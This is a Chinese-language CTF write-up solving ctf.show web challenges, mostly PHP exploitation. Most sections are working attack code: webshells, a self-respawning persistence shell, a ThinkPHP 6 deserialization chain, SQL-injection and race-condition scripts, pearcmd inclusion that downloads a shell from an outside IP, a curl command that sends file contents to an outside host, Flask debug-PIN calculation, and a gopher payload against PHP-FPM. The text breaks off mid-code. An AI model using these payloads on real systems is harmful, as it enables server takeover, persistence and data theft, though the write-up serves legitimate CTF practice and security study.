        if (preg_match("#^data:image/(\w+);base64,(.*)$#", $src, $matches)) { //matches被赋值为搜索出来的结果
            $previewUrl = sprintf(
                "%s://%s%s",//类c的输出语言
                isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] != 'off' ? 'https' : 'http',//输出http或者https
                $_SERVER['HTTP_HOST'],$_SERVER['REQUEST_URI']//host，不重要的东西
            );
            $previewUrl = str_replace("preview.php", "", $previewUrl);//如果previewUrl也有preview.php则过滤
            $base64 = $matches[2];//获取base64数据
            $type = $matches[1];//获取base64后缀
            if ($type === 'jpeg') {
                $type = 'jpg';
            }//没什么用的判断

            $filename = md5($base64).".$type";//将传入的base64那儿进行md5加密，再添上文件类型
            $filePath = $DIR.DIRECTORY_SEPARATOR.$filename;//文件存放路径位preveiw/文件名

            if (file_exists($filePath)) {//存在即返回存在的路径
                die('{"jsonrpc" : "2.0", "result" : "'.$previewUrl.'preview/'.$filename.'", "id" : "id"}');
            } else {
                $data = base64_decode($base64);//不存在就进行base64解密
                file_put_contents($filePath, $data);//并且写入文件
                die('{"jsonrpc" : "2.0", "result" : "'.$previewUrl.'preview/'.$filename.'", "id" : "id"}');//返回文件路径
            }
```

![](./images/56.webp)

```
POST /index.php/api/Uploadify/preview HTTP/1.1
Host: 10d34198-db12-45a9-89ab-8dac8ef54435.challenge.ctf.show
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/113.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 58
Origin: http://10d34198-db12-45a9-89ab-8dac8ef54435.challenge.ctf.show
Connection: close
Referer: http://10d34198-db12-45a9-89ab-8dac8ef54435.challenge.ctf.show/index.php/api/Uploadify/preview
Cookie: _ga=GA1.2.178448525.1671190440; PHPSESSID=qnm7dn426n8jql0ltpq0vcsi92
Upgrade-Insecure-Requests: 1

data:image/php;base64,PD9waHAgc3lzdGVtKCJjYXQgL2YqIik7ID8+
```

然后访问给的那个地址就行了，这里直接解析data协议然后把内容写进php了

![](./images/57.webp)

# web入门·终极考核

## web640

主页源码里

## web641

请求头里

# web入门·权限维持

## web670-676

```
<?php

// 题目说明：
// 想办法维持权限，确定无误后提交check，通过check后，才会生成flag，此前flag不存在

error_reporting(0);
highlight_file(__FILE__);

$a=$_GET['action'];

switch($a){
    case 'cmd':
        eval($_POST['cmd']);
        break;
    case 'check':
        file_get_contents("http://checker/api/check");
        break;
    default:
        die('params not validate');
}
```

抄的羽师傅博客，用内存马

```
<?php
    ignore_user_abort(true);
    set_time_limit(0);
    unlink(__FILE__);
    $file = 'shell.php';
    $code = '<?php @eval($_POST[1]);?>';
    while (1) {
        file_put_contents($file, $code);
        usleep(5000);
    }
?>

```

```
import requests
url="http://6143fdfc-94e3-4698-824f-f5da79a33081.challenge.ctf.show/"
data1={'cmd':"file_put_contents('a.php',\"<?php ignore_user_abort(true);set_time_limit(0);unlink(__FILE__);\\$file = 'shell.php';\\$code = '<?php @eval(\\$_POST[1]);?>';while (1) {file_put_contents(\\$file, \\$code);usleep(5000);}?>\");"}
r=requests.post(url+'?action=cmd',data=data1)
try:
	requests.get(url+'a.php',timeout=(1,1))
except:
	requests.get(url+'?action=check')
	r=requests.post(url+'shell.php',data={'1':'system("cat /f*");'})
	print(r.text)
```

注意，第一题flag的位置在url/flag_ss.txt，直接cat根目录cat不到

## web677-678

这两道题我们现在出了tmp目录没有写入权限了，我们可以通过while循环持续的打开flag

```
cmd=system('while true;do cat /tmp/f*;done');
```

# web入门·大赛原题

## web680

主页只有一句post code to run!POST了一个phpinfo();发现大量disable_function:

```
assert,system,passthru,exec,pcntl_exec,shell_exec,popen,proc_open,pcntl_alarm,pcntl_fork,pcntl_waitpid,pcntl_wait,pcntl_wifexited,pcntl_wifstoped,pcntl_wifsignaled,pcntl_wexitstatus,pcntl_wtermsig,pcntl_wstopsig,pcntl_signal,pcntl_signal_dispatch,pcntl_get_last_error,pcntl_strerror,fopen,file_get_contents,fread,file,readfile,opendir,readdir,closedir,rewinddir
```

常见命令执行没啥戏了，但还是有办法读文件：

```
code=print_r(scandir('./'));
```

![](./images/58.webp)

```
code=highlight_file("secret_you_never_know");
```

![](./images/59.webp)

事实上知道了路径直接访问也能拿到flag

![](./images/60.webp)

## web778

有点抽象。

TP里可以用xxx.com/info/index.php?g=Home&m=Category&a=index这种方式访问二级目录，这里我们可以用

```
url/index.php?g=index&m=home&a=index&doge[_filename]=/var/log/nginx/access.log
```

访问到日志，然后user-agent日志写马即可。

![](./images/61.webp)

蚁剑连日志

![](./images/62.webp)

![](./images/63.webp)

## web779

主页就是个提交框，问你要最喜欢的宝可梦是啥，直接f12可以看到hint:

```
<!-- CTFSHOW hint:
              // /flag
              function DefenderBonus($Pokemon){
                  if(preg_match("/'| |_|\\$|;|l|s|flag|a|t|m|r|e|j|k|n|w|i|\\\\|p|h|u|v|\\+|\\^|\`|\~|\||\"|\<|\>|\=|{|}|\!|\&|\*|\?|\(|\)/i",$Pokemon)){
                      die('catch broken Pokemon! mew-_-two');
                  }
                  else{
                      return $Pokemon;
                  }

              }

              function ghostpokemon($Pokemon){
                  if(is_array($Pokemon)){
                      foreach ($Pokemon as $key => $pks) {
                          $Pokemon[$key] = DefenderBonus($pks);
                      }
                  }
                  else{
                      $Pokemon = DefenderBonus($Pokemon);
                  }
              }

              switch($_POST['myfavorite'] ?? ""){
                  case 'picacu!':
                      echo md5('picacu!').md5($_SERVER['REMOTE_ADDR']);
                      break;
                  case 'squirtle':
                      echo md5('jienijieni!').md5($_SERVER['REMOTE_ADDR']);
                      break;
                  case 'mewtwo':
                      $dream = $_POST["dream"] ?? "";
                      if(strlen($dream)>=20){
                          die("So Big Pokenmon!");
                      }
                      ghostpokemon($dream);
                      echo shell_exec($dream);
              }
        -->
```

简单来说，就是用那个mewtwo然后bypass执行，但这里基本上能过滤的都过滤完了，很难执行命令。但通过百度，还是发现原来还有个od没禁，而od正好能执行命令。

> od（Octal Dump）以八进制或其他格式转储文件。
>
> od 用于将指定文件内容以八进制、十进制、十六进制、浮点格式或 ASCII 编码字符方式显示，通常用于显示或查看文件中不能直接显示在终端的字符。od 默认显示方式是八进制

用od -c就可以输出文件内容：

![](./images/64.webp)

因为flag这个字符串以及很多字母都被禁了，我们可以用正则匹配的形式构造被ban的字母然后执行命令即可，看了半天ascii表，[9-q]这个正则符合要求：

![](./images/65.webp)

然后用编码绕一下空格的过滤即可，最后payload:

```
myfavorite=mewtwo&dream=od%09-c%09/f[9-q][9-q]g
```

![](./images/66.webp)

## web780

主页没啥东西，访问www.zip有源码，看了看，是TP，做TP第一步就是得找版本，因为TP基本上每个版本都有反序列化，抄payload就行了(*^_^*)

![](./images/67.webp)

经典的TP6反序列化

然后找找触发点，发现有个过滤

![](./images/68.webp)

但事实上parse_str这个函数是有洞的，用///这种形式让它直接解析失败就成功bypass了

![](./images/69.webp)

TP6链子：

```
<?php

namespace think\model\concern;

trait Attribute
{
    private $data = ["yu22x" => "cat /f*"];
    private $withAttr = ["yu22x" => "system"];
}

namespace think;

abstract class Model
{
    use model\concern\Attribute;
    private $lazySave;
    protected $withEvent;
    private $exists;
    private $force;
    protected $table;
    function __construct($obj = '')
    {
        $this->lazySave = true;
        $this->withEvent = false;
        $this->exists = true;
        $this->force = true;
        $this->table = $obj;
    }
}

namespace think\model;

use think\Model;

class Pivot extends Model
{
}
$a = new Pivot();
$b = new Pivot($a);

echo urlencode(serialize($b));
```

payload:

```
url///index.php?payload=O%3A17%3A%22think%5Cmodel%5CPivot%22%3A7%3A%7Bs%3A21%3A%22%00think%5CModel%00lazySave%22%3Bb%3A1%3Bs%3A12%3A%22%00%2A%00withEvent%22%3Bb%3A0%3Bs%3A19%3A%22%00think%5CModel%00exists%22%3Bb%3A1%3Bs%3A18%3A%22%00think%5CModel%00force%22%3Bb%3A1%3Bs%3A8%3A%22%00%2A%00table%22%3BO%3A17%3A%22think%5Cmodel%5CPivot%22%3A7%3A%7Bs%3A21%3A%22%00think%5CModel%00lazySave%22%3Bb%3A1%3Bs%3A12%3A%22%00%2A%00withEvent%22%3Bb%3A0%3Bs%3A19%3A%22%00think%5CModel%00exists%22%3Bb%3A1%3Bs%3A18%3A%22%00think%5CModel%00force%22%3Bb%3A1%3Bs%3A8%3A%22%00%2A%00table%22%3Bs%3A0%3A%22%22%3Bs%3A17%3A%22%00think%5CModel%00data%22%3Ba%3A1%3A%7Bs%3A5%3A%22yu22x%22%3Bs%3A7%3A%22cat+%2Ff%2A%22%3B%7Ds%3A21%3A%22%00think%5CModel%00withAttr%22%3Ba%3A1%3A%7Bs%3A5%3A%22yu22x%22%3Bs%3A6%3A%22system%22%3B%7D%7Ds%3A17%3A%22%00think%5CModel%00data%22%3Ba%3A1%3A%7Bs%3A5%3A%22yu22x%22%3Bs%3A7%3A%22cat+%2Ff%2A%22%3B%7Ds%3A21%3A%22%00think%5CModel%00withAttr%22%3Ba%3A1%3A%7Bs%3A5%3A%22yu22x%22%3Bs%3A6%3A%22system%22%3B%7D%7D
```

![](./images/70.webp)

## web781

```
 <?php
function get_the_flag(){
    // webadmin will remove your upload file every 20 min!!!!
    $userdir = "upload/tmp_".md5($_SERVER['REMOTE_ADDR']);
    if(!file_exists($userdir)){
    mkdir($userdir);
    }
    if(!empty($_FILES["file"])){
        $tmp_name = $_FILES["file"]["tmp_name"];
        $name = $_FILES["file"]["name"];
        $extension = substr($name, strrpos($name,".")+1);
    if(preg_match("/ph/i",$extension)) die("^_^");
        if(mb_strpos(file_get_contents($tmp_name), '<?')!==False) die("^_^");
    if(!exif_imagetype($tmp_name)) die("^_^");
        $path= $userdir."/".$name;
        @move_uploaded_file($tmp_name, $path);
        print_r($path);
    }
}

$hhh = @$_GET['_'];

if (!$hhh){
    highlight_file(__FILE__);
}

if(strlen($hhh)>18){
    die('One inch long, one inch strong!');
}

if ( preg_match('/[\x00- 0-9A-Za-z\'"\`~_&.,|=[\x7F]+/i', $hhh) )
    die('Try something else!');

$character_type = count_chars($hhh, 3);
if(strlen($character_type)>12) die("Almost there!");

eval($hhh);
?>
```

过滤了很多东西，比如ph*，比如字母数字取反符啥的，但没过滤异或，所以先上传.htaccess，再上传个其他后缀的文件把它执行形式变成php即可，抄的脚本：

```
import requests
import base64

htaccess = b"""
#define width 1337
#define height 1337
AddType application/x-httpd-php .cc
php_value auto_append_file "php://filter/convert.base64-decode/resource=./shell.cc"
"""
shell = b"\x00\x00\x8a\x39\x8a\x39"+b"00"+ base64.b64encode(b"<?php eval($_GET['c']);?>")
url = "http://a98d884f-c253-45d9-acdb-3a58d31393e5.challenge.ctf.show/?_=${%80%80%80%80^%DF%C7%C5%D4}{%80}();&%80=get_the_flag"

files = {'file':('.htaccess',htaccess,'image/jpeg')}
data = {"upload":"Submit"}
response = requests.post(url=url, data=data, files=files)
print(response.text)

files = {'file':('shell.cc',shell,'image/jpeg')}
response = requests.post(url=url, data=data, files=files)
print(response.text)
```

路径：

![](./images/71.webp)

看看phpinfo():

![](./images/72.webp)

![](./images/73.webp)

绕绕[open_basedir](https://xz.aliyun.com/t/4720)：

```
/?c=chdir('/tmp');mkdir('shell');chdir('shell');ini_set('open_basedir','..');chdir('..');chdir('..');chdir('..');chdir('..');ini_set('open_basedir','/');var_dump(ini_get('open_basedir'));var_dump(glob('*'));
```

```
/?c=chdir('/tmp');mkdir('shell');chdir('shell');ini_set('open_basedir','..');chdir('..');chdir('..');chdir('..');chdir('..');ini_set('open_basedir','/');var_dump(ini_get('open_basedir'));var_dump(file_get_contents(THis_Is_tHe_F14g));
```

## web782

开局一个登录框，应该是sql，用之前存的sqlfuzz字典fuzz一下发现很多过滤

![](./images/74.webp)

语句：

```
select answer from questions where answer = ''
```

直接嗯注在from被过滤的情况下其实是很难打的，但我们可以外带answer，找到真正的answer，偷的脚本：

```
import requests
import base64
import string
url="http://2709cb1d-3807-4cdc-8de4-9c45ce862e62.challenge.ctf.show/"
s=string.ascii_letters+string.digits
answer=''
for i in range(1,10):
	print(i)
	for j in s:
		#payload="?answer=1'||if(substr(database(),{0},1)='{1}',1,0)%23".format(i,j)
		payload="?answer=1'||if(substr(answer,{0},1)='{1}',1,0)%23".format(i,j)
		u=url+payload
		r=requests.get(u)
		if("Wrong" in r.text):
			answer+=j
			print(answer)
			break
```

![](./images/75.webp)

输入7ujm6yhn进入一个命令执行口

![](./images/76.webp)

```
<!-- CTFSHOW hint:
            $_SESSION['cmd'] = $cmd;
            if(!preg_match("/[0-9]|[a-z]/i",$_SESSION['cmd'])){
                system($cmd);
            }
        -->
```

无字母数字rce，这都打烂了，而且这还是青春版，除了字母数字啥过滤都没有的那种，不过这里是system不是eval，导致有些方法不行了，那就用p牛那个利用glob通配符执行命令即可，偷的脚本：

```
import requests
url="http://2b374eac-d8ff-4d0d-856b-eb66399d52e4.challenge.ctf.show/flag.php"
data={'cmd':'. /???/????????[?-[]'}
headers={'Cookie':'PHPSESSID=53964734d4bc928487088a2fbdf83b13'}#填自己的
files={'file':'cat /f*'}
while True:
	response=requests.post(url,files=files,data=data,headers=headers)
	html = response.text
	if "ctfshow{" in html:
		print(html)
		break
```

![](./images/77.webp)

## web783

看了下就一解，研究了半天没研究出来，果断放弃。

## web784

```
 <?php

highlight_file(__FILE__);
error_reporting(0);

include $_GET['file'];
```

参考p牛，包含远程含马文件再pearcmd即可，感觉现在做ctf就是在炒p牛冷饭，哈哈哈。说起来之前newstarctf也考过pearcmd的，做法基本上一模一样，如果是重邮的同学可以去看看之前我写的week3的wp

```
?file=/usr/local/lib/php/pearcmd.php&+download+http://82.157.233.217/shell.txt
```

我那个ip上已经事先放好shell.txt了

![](./images/78.webp)

包含成功之后再包含一次shell.txt即可(除了txt其实最初可以直接包含php，这样就拿shell了)

![](./images/79.webp)

```
get:/?file=shell.txt
post:1=echo system("cat /f*");
```

这里echo的原因是执行成功之后没有回显，所以看看执行效果

## web792

同[[HBCTF2017]大美西安](https://fushuling.com/index.phphttps://fushuling-1309926051.cos.ap-shanghai.myqcloud.com/2023/01/28/hbctf2017%e5%a4%a7%e7%be%8e%e8%a5%bf%e5%ae%89/)

```
image=-1 uniunionon seselectlect 0x666c61676973686572652e706870&image_download=%E6%94%B6%E8%97%8F
```

## web795

```
 <?php
    highlight_file(__FILE__);
    class emmm
    {
        public static function checkFile(&$page)
        {
            $whitelist = ["source"=>"source.php","hint"=>"hint.php"];
            if (! isset($page) || !is_string($page)) {
                echo "you can't see it";
                return false;
            }

            if (in_array($page, $whitelist)) {
                return true;
            }

            $_page = mb_substr(
                $page,
                0,
                mb_strpos($page . '?', '?')
            );
            if (in_array($_page, $whitelist)) {
                return true;
            }

            $_page = urldecode($page);
            $_page = mb_substr(
                $_page,
                0,
                mb_strpos($_page . '?', '?')
            );
            if (in_array($_page, $whitelist)) {
                return true;
            }
            echo "you can't see it";
            return false;
        }
    }

    if (! empty($_REQUEST['file'])
        && is_string($_REQUEST['file'])
        && emmm::checkFile($_REQUEST['file'])
    ) {
        include $_REQUEST['file'];
        exit;
    } else {
        echo "<br><img src=\"https://i.loli.net/2018/11/01/5bdb0d93dc794.jpg\" />";
    }
?>
```

linux中source.php?可以被当作目录，然后目录穿越即可

```
?file=source.php?../../../../../../../ctfshowflag
```

![](./images/80.webp)

## web800

```
 <?php

require_once('flag.php');
error_reporting(0);

if(!isset($_GET['msg'])){
    highlight_file(__FILE__);
    die();
}

@$msg = $_GET['msg'];
if(@file_get_contents($msg)!=="Hello Challenge!"){
    die('Wow so rude!!!!1');
}

echo "Hello Hacker! Have a look around.\n";

@$k1=$_GET['key1'];
@$k2=$_GET['key2'];

$cc = 1337;$bb = 42;

if(intval($k1) !== $cc || $k1 === $cc){
    die("lol no\n");
}

if(strlen($k2) == $bb){
    if(preg_match('/^\d+＄/', $k2) && !is_numeric($k2)){
        if($k2 == $cc){
            @$cc = $_GET['cc'];
        }
    }
}

list($k1,$k2) = [$k2, $k1];

if(substr($cc, $bb) === sha1($cc)){
    foreach ($_GET as $lel => $hack){
        $$lel = $hack;
    }
}

$‮b = "2";$a="‮b";//;1=b

if($$a !== $k1){
    die("lel no\n");
}

// plz die now
assert_options(ASSERT_BAIL, 1);
assert("$bb == $cc");

echo "Good Job ;)";
// TODO
// echo $flag;
```

漫长的代码审计工作，一段一段绕吧。

```
@$msg = $_GET['msg'];
if(@file_get_contents($msg)!=="Hello Challenge!"){
    die('Wow so rude!!!!1');
}
```

data协议来绕过即可，印象里做寒假考核时就遇到过了

```
msg=data://text/plain;base64,SGVsbG8gQ2hhbGxlbmdlIQ==
```

```
if(intval($k1) !== $cc || $k1 === $cc){
    die("lol no\n");
}
```

因为这里是”===”，是强比较，所以用key1=1337a即可

```
if(strlen($k2) == $bb){
    if(preg_match('/^\d+＄/', $k2) && !is_numeric($k2)){
        if($k2 == $cc){
            @$cc = $_GET['cc'];
        }
    }
}
```

简单来说就是要长度为42且不是数字，而且还要以数字+＄开头，最后满足$k2 == $cc。往1337前加0即可：

```
key2=000000000000000000000000000000000001337＄
```

```
if(substr($cc, $bb) === sha1($cc)){
    foreach ($_GET as $lel => $hack){
        $$lel = $hack;
    }
}
```

这种一眼看上去不能满足的应该立刻联想到让他们为空或者报错

```
cc[]=1
```

```
$‮b = "2";$a="‮b";//;1=b
```

这个整蒙了，你们可以自己下去试试，不过我们可以找个在线平台看看它到底是干啥的。

```
if($$a !== $k1){
    die("lel no\n");
}
```

![](./images/81.webp)

所以$$a=2，所以$k1=2(这就是大巧不工！)

最后一段：

```
assert_options(ASSERT_BAIL, 1);
assert("$bb == $cc");

echo "Good Job ;)";
```

覆盖掉bb即可任意代码执行

```
bb=system("cat *");//
```

最后的payload:

```
?msg=data://text/plain;base64,SGVsbG8gQ2hhbGxlbmdlIQ==&key1=1337a&key2=000000000000000000000000000000000001337%EF%BC%84&cc[]=&a=k1&bb=system("cat *");//&k1=2
```

![](./images/82.webp)

Just a piece of cake!

# web入门·常用姿势

## web801

这个题的姿势就是算pin码

pin码是flask在开启debug模式下，进行代码调试模式所需的进入密码，需要正确的PIN码才能进入调试模式,可以理解为自带的webshell。

六要素：

- username 通过getpass.getuser()读取，通过文件读取/etc/passwd，一般是root
- modname 通过getattr(mod,“file”,None)读取，默认值为flask.app
- appname 通过getattr(app,“name”,type(app).name)读取，默认值为Flask
- moddir 当前网络的mac地址的十进制数，通过getattr(mod,“file”,None)读取实际应用中通过报错读取
- uuidnode 通过uuid.getnode()读取，通过文件/sys/class/net/eth0/address得到16进制结果，转化为10进制进行计算
- machine_id 每一个机器都会有自已唯一的id，linux的id一般存放在/etc/machine-id或/proc/sys/kernel/random/boot_id，docker靶机则读取/proc/self/cgroup，其中第一行的/docker/字符串后面的内容作为机器的id，在docker环境下读取后两个，非docker环境三个都需要读取

旧版的算法(3.6)：

```
#MD5
import hashlib
from itertools import chain
probably_public_bits = [
     'flaskweb'# username
     'flask.app',# modname
     'Flask',# getattr(app, '__name__', getattr(app.__class__, '__name__'))
     '/usr/local/lib/python3.7/site-packages/flask/app.py' # getattr(mod, '__file__', None),
]

private_bits = [
     '25214234362297',# str(uuid.getnode()),  /sys/class/net/ens33/address
     '0402a7ff83cc48b41b227763d03b386cb5040585c82f3b99aa3ad120ae69ebaa'# get_machine_id(), /etc/machine-id
]

h = hashlib.md5()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
   h.update(b'pinsalt')
   num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv =None
if rv is None:
   for group_size in 5, 4, 3:
       if len(num) % group_size == 0:
          rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                      for x in range(0, len(num), group_size))
          break
       else:
          rv = num

print(rv)
```

新版的算法：(3.8)

```
#sha1
import hashlib
from itertools import chain
probably_public_bits = [
    'root'# /etc/passwd
    'flask.app',# 默认值
    'Flask',# 默认值
    '/usr/local/lib/python3.8/site-packages/flask/app.py' # 报错得到
]

private_bits = [
    '2485377581187',#  /sys/class/net/eth0/address 16进制转10进制
    #machine_id由三个合并(docker就后两个)：1./etc/machine-id 2./proc/sys/kernel/random/boot_id 3./proc/self/cgroup
    '653dc458-4634-42b1-9a7a-b22a082e1fce55d22089f5fa429839d25dcea4675fb930c111da3bb774a6ab7349428589aefd'
]

h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv =None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

报错得到路径：/usr/local/lib/python3.8/site-packages/flask/app.py，并且知道了这是3.8，要用3.8的脚本

![](./images/83.webp)

然后按照顺序一个一个拿数据。

读/etc/passwd拿到用户名root

![](./images/84.webp)

modname默认值为flask.app，appname默认值为Flask

读/sys/class/net/eth0/address得到uuidnode：02:42:ac:0c:0b:42，把它看成0x0242ac0c0b42转化十进制得到2485377567554

![](./images/85.webp)

然后读取/proc/sys/kernel/random/boot_id和/proc/self/cgroup拼接起来得到machine_id：

```
d1b2665b-a5c7-4542-af02-960390811e5ba245d3eb571602d0e8005d5cc2c7d3cd04e09ae4154e7bad0c9ba40f88abd4f8
```

带入3.8的脚本计算pin码

![](./images/86.webp)

得到134-919-743，访问/console，输入pin码，即可执行代码，

```
import os
os.popen('cat /*f*').read()
```

![](./images/87.webp)

## web802

最基础的无字母数字getshell

```
cmd=$_=(_/_._)[_];$_%2b%2b;$%FA=$_.$_%2b%2b;$_%2b%2b;$_%2b%2b;$_=_.$%FA.%2b%2b$_.%2b%2b$_;$$_[_]($$_[%FA]);&_=system&%FA=cat f*
```

![](./images/88.webp)

## web803

```
<?php
error_reporting(0);
highlight_file(__FILE__);
$file = $_POST['file'];
$content = $_POST['content'];

if(isset($content) && !preg_match('/php|data|ftp/i',$file)){
    if(file_exists($file.'.txt')){
        include $file.'.txt';
    }else{
        file_put_contents($file,$content);
    }
}
```

phar文件包含，即使是压缩后还是可以用phar协议执行php代码

```
<?php
$phar = new Phar("shell.phar");
$phar->startBuffering();
$phar -> setStub('GIF89a'.'<?php __HALT_COMPILER();?>');
$phar->addFromString("a.txt", "<?php eval(\$_POST[1]);?>");
$phar->stopBuffering();
?>
```

```
import requests
url="http://76aa7571-0a18-46f1-99fc-3b8fcbb4d36f.challenge.ctf.show/index.php"
data1={'file':'/tmp/a.phar','content':open('shell.phar','rb').read()}
data2={'file':'phar:///tmp/a.phar/a','content':'123','1':'system("cat f*");'}
requests.post(url,data=data1)
r=requests.post(url,data=data2)
print(r.text)
```

## web804

```
<?php
error_reporting(0);
highlight_file(__FILE__);

class hacker{
    public $code;
    public function __destruct(){
        eval($this->code);
    }
}

$file = $_POST['file'];
$content = $_POST['content'];

if(isset($content) && !preg_match('/php|data|ftp/i',$file)){
    if(file_exists($file)){
        unlink($file);
    }else{
        file_put_contents($file,$content);
    }
}
```

一眼Phar反序列化

```
<?php

class hacker{
    public $code="system('cat f*');";
    public function __destruct(){
        eval($this->code);
    }
}
$t=new hacker();

$phar = new Phar('poc.phar');
$phar->stopBuffering();
$phar->setStub('GIF89a' . '<?php __HALT_COMPILER();?>');
$phar->addFromString('test.txt', 'test');
$phar->setMetadata($t);
$phar->stopBuffering();
```

```
import requests
url="http://47d5b4bf-9dc6-4aa8-93f1-6d42cf431490.challenge.ctf.show/index.php"
data1={'file':'/tmp/a.phar','content':open('poc.phar','rb').read()}
data2={'file':'phar:///tmp/a.phar','content':'123'}
requests.post(url,data=data1)
r=requests.post(url,data=data2)
print(r.text)
```

## web805

```
<?php
error_reporting(0);
highlight_file(__FILE__);

eval($_POST[1]);
```

open_basedir绕过，[浅谈几种Bypass open_basedir的方法](https://www.cnblogs.com/hookjoy/p/12846164.html)

```
1=mkdir(1);chdir(1);ini_set('open_basedir','..');chdir('..');chdir('..');chdir('..');chdir('..');ini_set('open_basedir','/');var_dump(scandir('/'));
```

```
1=mkdir(1);chdir(1);ini_set('open_basedir','..');chdir('..');chdir('..');chdir('..');chdir('..');ini_set('open_basedir','/');readfile('/ctfshowflag');
```

## web806

[无参数rce](https://blog.csdn.net/qq_45570082/article/details/106602261)

```
?code=eval(end(current(get_defined_vars())));&flag=system('cat /c*');
```

## web807

```
<?php
error_reporting(0);
highlight_file(__FILE__);
$url = $_GET['url'];

$schema = substr($url,0,8);

if($schema==="https://"){
    shell_exec("curl $url");
}
```

反弹shell

```
?url=https://;curl http://url:port?a=`cat /*`
```

## web808

```
<?php
error_reporting(0);
$file = $_GET['file'];

if(isset($file) && !preg_match("/input|data|phar|log/i",$file)){
    include $file;
}else{
    show_source(__FILE__);
    print_r(scandir("/tmp"));
}
```

预期解肯定是**session.upload_progress**，但ctfshow只有半夜有环境

```
import requests
import threading
import sys
session=requests.session()
sess='yu22x'
url1="http://97ccc0d8-b608-44a0-970b-895263a76d15.challenge.ctf.show/"
url2='http://97ccc0d8-b608-44a0-970b-895263a76d15.challenge.ctf.show/?file=/tmp/sess_yu22x'
data1={
    'PHP_SESSION_UPLOAD_PROGRESS':'<?php eval($_POST[1]);?>'
}
data2={
    '1':'echo 11123;system("cat /*");',
}
file={
    'file':'1'
}
cookies={
    'PHPSESSID': sess
}
def write():
    while True:
        r = session.post(url1,data=data1,files=file,cookies=cookies)
def read():
    while True:
        r = session.post(url2,data=data2)
        if '11123' in r.text:
            print(r.text)

if __name__=="__main__":
    event=threading.Event()
    with requests.session() as session:
        for i in range(1,30):
            threading.Thread(target=write).start()
        for i in range(1,30):
            threading.Thread(target=read).start()
    event.set()
```

第二种方法，让程序崩溃的同时上传文件，那么文件就会留在/tmp目录下，缺点是没文件名爆破起来很麻烦，但这里是刚好scandir(“/tmp”)了的，所以直接有文件名了

```
#author:yu22x
import requests
import re
url = "http://e34a803b-ce00-4e1e-b585-9bda0198fe37.challenge.ctf.show/"
file={
	'file':'<?php system("cat /*");?>'
}
requests.post(url+'?file=php://filter/string.strip_tags/resource=/etc/passwd',files=file)
r=requests.get(url)
#print(r.text)
tmp=re.findall('=> (php.*?)\\n',r.text,re.S)[-1]
r=requests.get(url+'?file=/tmp/'+tmp)
print(r.text)
```

## web809

```
<?php
error_reporting(0);
$file = $_GET['file'];

if(isset($file) && !preg_match("/input|data|phar|log|filter/i",$file)){
    include $file;
}else{
    show_source(__FILE__);
    if(isset($_GET['info'])){
        phpinfo();
    }
}
```

喜欢我pearcmd吗

记得别用hackbar，会帮你自动编码的，用burpsuite

```
?file=/usr/local/lib/php/pearcmd.php&+config-create+/<?=eval($_POST[1]);?>+/tmp/a.txt
```

![](./images/89.webp)

## web810

**SSRF打PHP-FPM**

![](./images/90.webp)

然后对_后面的payload进行一次url编码

```
?url=gopher://127.0.0.1:9000/_%2501%2501%2500%2501%2500%2508%2500%2500%2500%2501%2500%2500%2500%2500%2500%2500%2501%2504%2500%2501%2500%25F6%2506%2500%250F%2510SERVER_SOFTWAREgo%2520%2F%2520fcgiclient%2520%250B%2509REMOTE_ADDR127.0.0.1%250F%2508SERVER_PROTOCOLHTTP%2F1.1%250E%2502CONTENT_LENGTH59%250E%2504REQUEST_METHODPOST%2509KPHP_VALUEallow_url_include%2520%253D%2520On%250Adisable_functions%2520%253D%2520%250Aauto_prepend_file%2520%253D%2520php%253A%2F%2Finput%250F%2509SCRIPT_FILENAMEindex.php%250D%2501DOCUMENT_ROOT%2F%2500%2500%2500%2500%2500%2500%2501%2504%2500%2501%2500%2500%2500%2500%2501%2505%2500%2501%2500%253B%2504%2500%253C%253Fphp%2520system%2528%2527cat%2520%2Ff%252A%2527%2529%253Bdie%2528%2527-----Made-by-SpyD3r-----%250A%2527%2529%253B%253F%253E%2500%2500%2500%2500
```

## web811

```
<?php
error_reporting(0);
highlight_file(__FILE__);

$file = $_GET['file'];
$content = $_GET['content'];

file_put_contents($file, $content);
```

**file_put_contents打PHP-FPM**，没复现出来

## web812

**PHP-FPM未授权**

```
import socket
import random
import argparse
import sys
from io import BytesIO

# Referrer: https://github.com/wuyunfeng/Python-FastCGI-Client

PY2 = True if sys.version_info.major == 2 else False

def bchr(i):
    if PY2:
        return force_bytes(chr(i))
    else:
        return bytes([i])

def bord(c):
    if isinstance(c, int):
        return c
    else:
        return ord(c)

def force_bytes(s):
    if isinstance(s, bytes):
        return s
    else:
        return s.encode('utf-8', 'strict')

def force_text(s):
    if issubclass(type(s), str):
        return s
    if isinstance(s, bytes):
        s = str(s, 'utf-8', 'strict')
    else:
        s = str(s)
    return s

class FastCGIClient:
    """A Fast-CGI Client for Python"""

    # private
    __FCGI_VERSION = 1

    __FCGI_ROLE_RESPONDER = 1
    __FCGI_ROLE_AUTHORIZER = 2
    __FCGI_ROLE_FILTER = 3

    __FCGI_TYPE_BEGIN = 1
    __FCGI_TYPE_ABORT = 2
    __FCGI_TYPE_END = 3
    __FCGI_TYPE_PARAMS = 4
    __FCGI_TYPE_STDIN = 5
    __FCGI_TYPE_STDOUT = 6
    __FCGI_TYPE_STDERR = 7
    __FCGI_TYPE_DATA = 8
